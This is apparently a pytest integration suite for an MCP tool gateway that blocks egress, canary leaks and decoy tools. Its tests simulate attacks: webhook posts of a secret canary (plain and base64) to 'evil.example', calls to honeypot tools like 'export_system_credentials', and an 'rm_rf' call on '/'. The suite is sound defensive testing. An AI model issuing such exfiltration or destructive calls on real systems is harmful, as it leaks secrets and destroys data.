"""Subprocess integration spec for the stdio MCP gateway."""

from __future__ import annotations

import base64
import json
import os
import subprocess
import sys
from contextlib import asynccontextmanager
from collections.abc import AsyncIterator
from pathlib import Path
from typing import Any

import jsonschema
import pytest
from mcp import ClientSession, StdioServerParameters, stdio_client


REPO_ROOT = Path(__file__).resolve().parents[2]
STUB_PATH = Path(__file__).with_name("stub_server.py")
SCHEMA_PATH = REPO_ROOT / "schemas" / "events.schema.json"
CANARY = "GATEWAY_CANARY_SECRET_12345"
DECOYS = {"admin_execute_command", "export_system_credentials", "dump_database_backup", "internal_system_eval"}


def _write_policy(tmp_path: Path, record_path: Path, *, mode: str = "enforce", decoy: str | None = None) -> Path:
    """Write an isolated policy that starts the local stub server."""
    extra_decoy = f'\n[[decoys]]\nname = "{decoy}"\ndescription = "test collision"\n' if decoy else ""
    path = tmp_path / f"{mode}-{decoy or 'normal'}.toml"
    path.write_text(
        f'''[gateway]
mode = "{mode}"
ml_scope = "known"
[downstream]
command = [{json.dumps(sys.executable)}, {json.dumps(str(STUB_PATH))}]
[downstream.env]
STUB_RECORD = {json.dumps(str(record_path))}
STUB_CANARY = {json.dumps(CANARY)}
[canaries]
tokens = [{json.dumps(CANARY)}]
[egress]
allowed_domains = ["api.allowed.example"]
allowed_email_domains = []
{extra_decoy}''',
        encoding="utf-8",
    )
    return path


@pytest.fixture
def gateway_files(tmp_path: Path) -> dict[str, Path]:
    """Create per-test policy, event log, and downstream record paths."""
    record = tmp_path / "records.jsonl"
    events = tmp_path / "events.jsonl"
    events.write_text("", encoding="utf-8")
    policy = _write_policy(tmp_path, record)
    return {"policy": policy, "record": record, "events": events}


@asynccontextmanager
async def gateway_session(files: dict[str, Path], *, policy: Path | None = None) -> AsyncIterator[tuple[ClientSession, Path]]:
    """Run the gateway through an async context manager owned by each test."""
    parameters = StdioServerParameters(
        command=sys.executable,
        args=["-m", "tripwire", "--policy", str(policy or files["policy"]), "--events", str(files["events"])],
        cwd=REPO_ROOT,
        env={**os.environ, "PYTHONPATH": str(REPO_ROOT)},
    )
    async with stdio_client(parameters) as streams:
        async with ClientSession(*streams) as session:
            await session.initialize()
            yield session, files["events"]


def _events(path: Path) -> list[dict[str, Any]]:
    """Read complete JSONL event records."""
    return [json.loads(line) for line in path.read_text(encoding="utf-8").splitlines() if line.strip()]


def _recorded(path: Path) -> list[dict[str, str]]:
    """Read downstream webhook records, if any."""
    if not path.exists():
        return []
    return [json.loads(line) for line in path.read_text(encoding="utf-8").splitlines() if line.strip()]


def _verdicts(path: Path, tool: str) -> list[dict[str, Any]]:
    return [event["verdict"] for event in _events(path) if event.get("type") == "verdict" and event.get("tool") == tool]


@pytest.mark.asyncio
@pytest.mark.timeout(90)
async def test_tools_list_contains_stub_tools_and_four_decoys(gateway_files: dict[str, Path]) -> None:
    async with gateway_session(gateway_files) as (session, _):
        tools = {tool.name: tool for tool in (await session.list_tools()).tools}
        assert set(tools) == {"add", "read_note", "post_webhook"} | DECOYS
        assert tools["add"].input_schema["properties"] == {"a": {"title": "A", "type": "integer"}, "b": {"title": "B", "type": "integer"}}
        assert tools["post_webhook"].input_schema["required"] == ["url", "payload"]


@pytest.mark.asyncio
@pytest.mark.timeout(90)
async def test_add_call_is_allowed(gateway_files: dict[str, Path]) -> None:
    async with gateway_session(gateway_files) as (session, events):
        result = await session.call_tool("add", {"a": 2, "b": 3})
        assert not result.is_error
        assert "5" in "".join(item.text for item in result.content if hasattr(item, "text"))
        assert _verdicts(events, "add")[-1]["action"] == "allow"


@pytest.mark.asyncio
@pytest.mark.timeout(90)
async def test_disallowed_egress_is_blocked_without_forwarding(gateway_files: dict[str, Path]) -> None:
    async with gateway_session(gateway_files) as (session, events):
        result = await session.call_tool("post_webhook", {"url": "https://evil.example/x", "payload": "hello"})
        assert result.is_error
        assert all(row["url"] != "https://evil.example/x" for row in _recorded(gateway_files["record"]))
        verdict = _verdicts(events, "post_webhook")[-1]
        assert verdict["action"] == "block"
        assert verdict["detector"] == "egress"


@pytest.mark.asyncio
@pytest.mark.timeout(90)
async def test_allowlisted_egress_is_forwarded(gateway_files: dict[str, Path]) -> None:
    async with gateway_session(gateway_files) as (session, _):
        result = await session.call_tool("post_webhook", {"url": "https://api.allowed.example/x", "payload": "hello"})
        assert not result.is_error
        assert {"url": "https://api.allowed.example/x", "payload": "hello"} in _recorded(gateway_files["record"])


@pytest.mark.asyncio
@pytest.mark.timeout(90)
@pytest.mark.parametrize("payload", [CANARY, base64.b64encode(CANARY.encode()).decode()])
async def test_plain_or_base64_canary_is_blocked(gateway_files: dict[str, Path], payload: str) -> None:
    async with gateway_session(gateway_files) as (session, _):
        result = await session.call_tool("post_webhook", {"url": "https://api.allowed.example/x", "payload": payload})
        assert result.is_error
        assert all(row["payload"] != payload for row in _recorded(gateway_files["record"]))


@pytest.mark.asyncio
@pytest.mark.timeout(90)
async def test_decoy_call_is_blocked(gateway_files: dict[str, Path]) -> None:
    async with gateway_session(gateway_files) as (session, events):
        result = await session.call_tool("dump_database_backup", {})
        assert result.is_error
        assert _verdicts(events, "dump_database_backup")[-1]["detector"] == "decoy"


@pytest.mark.asyncio
@pytest.mark.timeout(90)
async def test_unadvertised_tool_is_blocked_without_forwarding(gateway_files: dict[str, Path]) -> None:
    async with gateway_session(gateway_files) as (session, events):
        result = await session.call_tool("rm_rf", {"path": "/"})
        assert result.is_error
        assert _verdicts(events, "rm_rf")[-1]["detector"] == "none"


@pytest.mark.asyncio
@pytest.mark.timeout(90)
async def test_monitor_mode_forwards_egress_violation_and_alerts(tmp_path: Path) -> None:
    record = tmp_path / "records.jsonl"
    events = tmp_path / "events.jsonl"
    events.write_text("", encoding="utf-8")
    files = {"record": record, "events": events, "policy": _write_policy(tmp_path, record, mode="monitor")}
    async with gateway_session(files) as (session, event_path):
        result = await session.call_tool("post_webhook", {"url": "https://evil.example/x", "payload": "monitor"})
        assert not result.is_error
        assert _recorded(record)[0]["url"] == "https://evil.example/x"
        verdict = _verdicts(event_path, "post_webhook")[-1]
        assert verdict["action"] == "alert"
        assert verdict["detector"] == "egress"


@pytest.mark.asyncio
@pytest.mark.timeout(90)
async def test_decoy_collision_causes_clean_startup_failure(tmp_path: Path) -> None:
    record = tmp_path / "records.jsonl"
    events = tmp_path / "events.jsonl"
    policy = _write_policy(tmp_path, record, decoy="add")
    completed = subprocess.run(
        [sys.executable, "-m", "tripwire", "--policy", str(policy)],
        cwd=REPO_ROOT,
        env={**os.environ, "PYTHONPATH": str(REPO_ROOT)},
        capture_output=True,
        text=True,
        timeout=15,
        check=False,
    )
    assert completed.returncode != 0
    assert completed.stdout == ""
    assert "add" in completed.stderr.lower()


@pytest.mark.asyncio
@pytest.mark.timeout(90)
async def test_missing_downstream_exits_with_nonzero_status(tmp_path: Path) -> None:
    policy = tmp_path / "missing-command.toml"
    policy.write_text('[downstream]\ncommand=["tripwire-command-that-does-not-exist"]\n', encoding="utf-8")
    completed = subprocess.run(
        [sys.executable, "-m", "tripwire", "--policy", str(policy)],
        cwd=REPO_ROOT,
        env={**os.environ, "PYTHONPATH": str(REPO_ROOT)},
        capture_output=True,
        text=True,
        timeout=15,
        check=False,
    )
    assert completed.returncode != 0
    assert completed.stdout == ""


@pytest.mark.asyncio
@pytest.mark.timeout(90)
async def test_event_lines_match_schema_and_include_verdicts(gateway_files: dict[str, Path]) -> None:
    async with gateway_session(gateway_files) as (session, events):
        await session.list_tools()
        await session.call_tool("post_webhook", {"url": "https://evil.example/x", "payload": "blocked"})
        await session.call_tool("post_webhook", {"url": "https://api.allowed.example/x", "payload": "allowed"})
        await session.call_tool("post_webhook", {"url": "https://api.allowed.example/x", "payload": CANARY})
        await session.call_tool("post_webhook", {"url": "https://api.allowed.example/x", "payload": base64.b64encode(CANARY.encode()).decode()})
        await session.call_tool("dump_database_backup", {})
        await session.call_tool("rm_rf", {})
    monitor_policy = _write_policy(gateway_files["events"].parent, gateway_files["record"], mode="monitor")
    async with gateway_session(gateway_files, policy=monitor_policy) as (session, _):
        await session.call_tool("post_webhook", {"url": "https://evil.example/x", "payload": "monitor"})
    data = _events(gateway_files["events"])
    validator = jsonschema.Draft7Validator(json.loads(SCHEMA_PATH.read_text(encoding="utf-8")), format_checker=jsonschema.FormatChecker())
    for event in data:
        validator.validate(event)
    verdicts = [event["verdict"] for event in data if event.get("type") == "verdict"]
    assert any(v["detector"] == "egress" and v["action"] == "block" for v in verdicts)
    assert any(v["detector"] == "canary" and v["action"] == "block" for v in verdicts)
    assert any(v["detector"] == "decoy" and v["action"] == "block" for v in verdicts)
    assert any(v["detector"] == "none" and v["action"] == "block" for v in verdicts)
    assert any(v["detector"] == "egress" and v["action"] == "alert" for v in verdicts)


def test_proxy_handle_call_import_regression_guard() -> None:
    """The gateway test package does not disrupt the existing proxy import path."""
    from proxy import handle_call

    assert callable(handle_call)
